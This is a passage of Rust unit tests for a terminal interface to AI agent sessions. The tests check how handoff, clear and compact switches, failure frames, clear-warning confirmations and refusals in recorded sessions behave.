    fn a_handoff_that_could_not_be_attached_ends_the_interface() {
        let mut view = attached_view("e1", 0);
        view.switch = Some(crate::maintenance::Switch::Handoff { name: None });
        apply(
            Frame::Failed {
                message: String::from("this connection has fallen too far behind"),
            },
            &mut view,
        );
        let ended = view.ended.clone().unwrap_or_default();
        assert!(
            ended.contains("fallen too far behind") && ended.contains("nanus sessions"),
            "{ended:?}"
        );
    }

    /// A failure with no switch pending is an ordinary refusal or a turn's ending, and the
    /// interface carries on.
    #[test]
    fn a_failure_with_no_switch_pending_does_not_end_the_interface() {
        let mut view = attached_view("e1", 0);
        apply(
            Frame::Failed {
                message: String::from("the model failed"),
            },
            &mut view,
        );
        assert!(view.ended.is_none());
    }

    /// A failure that ends a turn on screen is that turn's, not the switch's answer: the switch
    /// stays pending for the attachment that completes it.
    #[test]
    fn a_turns_failure_during_a_switch_leaves_the_switch_pending() {
        let mut view = attached_view("e1", 0);
        view.switch = Some(crate::maintenance::Switch::Clear {
            old_id: String::from("s-old"),
            name: None,
        });
        view.begin_turn(1);
        apply(
            Frame::Failed {
                message: String::from("the model failed"),
            },
            &mut view,
        );
        assert!(view.switch.is_some());
        assert!(
            view.ended.is_none(),
            "a turn's failure does not end the interface"
        );
    }

    /// `/clear`, `/handoff` and `/compact` wait while a draft runs or a switch is pending, and are
    /// sent when nothing is.
    #[test]
    fn a_session_control_waits_for_a_pending_draft_or_switch() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        start_compact(&mut source, &mut view);
        open_clear_dialog(&source, &mut view);
        assert!(view.clear_dialog.is_none(), "no warning while a draft runs");
        start_handoff(None, &mut source, &mut view);
        start_compact(&mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::CompactDraft],
            "only the first draft was asked for"
        );
        assert!(
            shown(&view)
                .iter()
                .any(|text| text.contains("a draft is running")),
            "{:?}",
            shown(&view)
        );

        let mut switching = attached_view("e1", 0);
        switching.switch = Some(crate::maintenance::Switch::Handoff { name: None });
        open_clear_dialog(&source, &mut switching);
        assert!(switching.clear_dialog.is_none());
        assert!(
            shown(&switching)
                .iter()
                .any(|text| text.contains("the conversation is changing")),
        );

        let mut idle = attached_view("e1", 0);
        open_clear_dialog(&source, &mut idle);
        assert!(
            idle.clear_dialog.is_some(),
            "an idle conversation can be cleared"
        );
    }

    /// A turn another viewer starts under an open clear warning is named by it, and the warning is
    /// a new question: a `y` that arrives at once is held until the keyboard is quiet again.
    #[test]
    fn a_turn_that_starts_under_the_clear_warning_is_named_and_asks_for_quiet_again() {
        let source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        open_clear_dialog(&source, &mut view);
        pause(&mut view);
        let quiet = view.clear_dialog.clone().expect("the warning is open");
        assert!(!crate::maintenance::clear_warning(&quiet).contains("stopped first"));
        apply(
            Frame::User {
                text: String::from("another viewer's prompt"),
            },
            &mut view,
        );
        let dialog = view
            .clear_dialog
            .clone()
            .expect("the warning is still open");
        assert!(dialog.busy);
        assert!(crate::maintenance::clear_warning(&dialog).contains("stopped first"));
        assert!(
            matches!(
                handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view),
                Outcome::Continue
            ),
            "the changed warning is not answered by a y pressed at once"
        );
        pause(&mut view);
        assert!(matches!(
            handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view),
            Outcome::ClearSession { .. }
        ));
    }

    /// A recording refuses `/handoff` and `/compact` with the stable codes a live agent would use.
    #[test]
    fn a_recordings_handoff_and_compaction_are_refused_with_their_codes() {
        let Routed::Say(handoff) = route_submission(String::from("/handoff"), false) else {
            panic!("a recording says why")
        };
        assert!(handoff.ends_with("(handoff_unavailable)"), "{handoff}");
        let Routed::Say(compact) = route_submission(String::from("/compact"), false) else {
            panic!("a recording says why")
        };
        assert!(compact.ends_with("(compact_unavailable)"), "{compact}");
        assert_eq!(
            route_submission(String::from("/compact"), true),
            Routed::Compact,
            "a live session routes it to the agent"
        );
    }

    /// A store that is never read, for a test that only wants a connection refused.
    async fn open_store_for_test() -> StoreHandle {
        // `NANUS_HOME` is read by the resolver; the temporary directory is what keeps a
        // test from touching the real one.
        let home = std::env::temp_dir().join("nanus-tui-test-store");
        let built = JsonlStore::new(home).await;
        built.map_or_else(
            |error| panic!("a store in the temporary directory: {error}"),
            JsonlStore::handle,
        )
    }
}

#[cfg(test)]
#[path = "runtime_accessibility.rs"]
mod accessibility_tests;
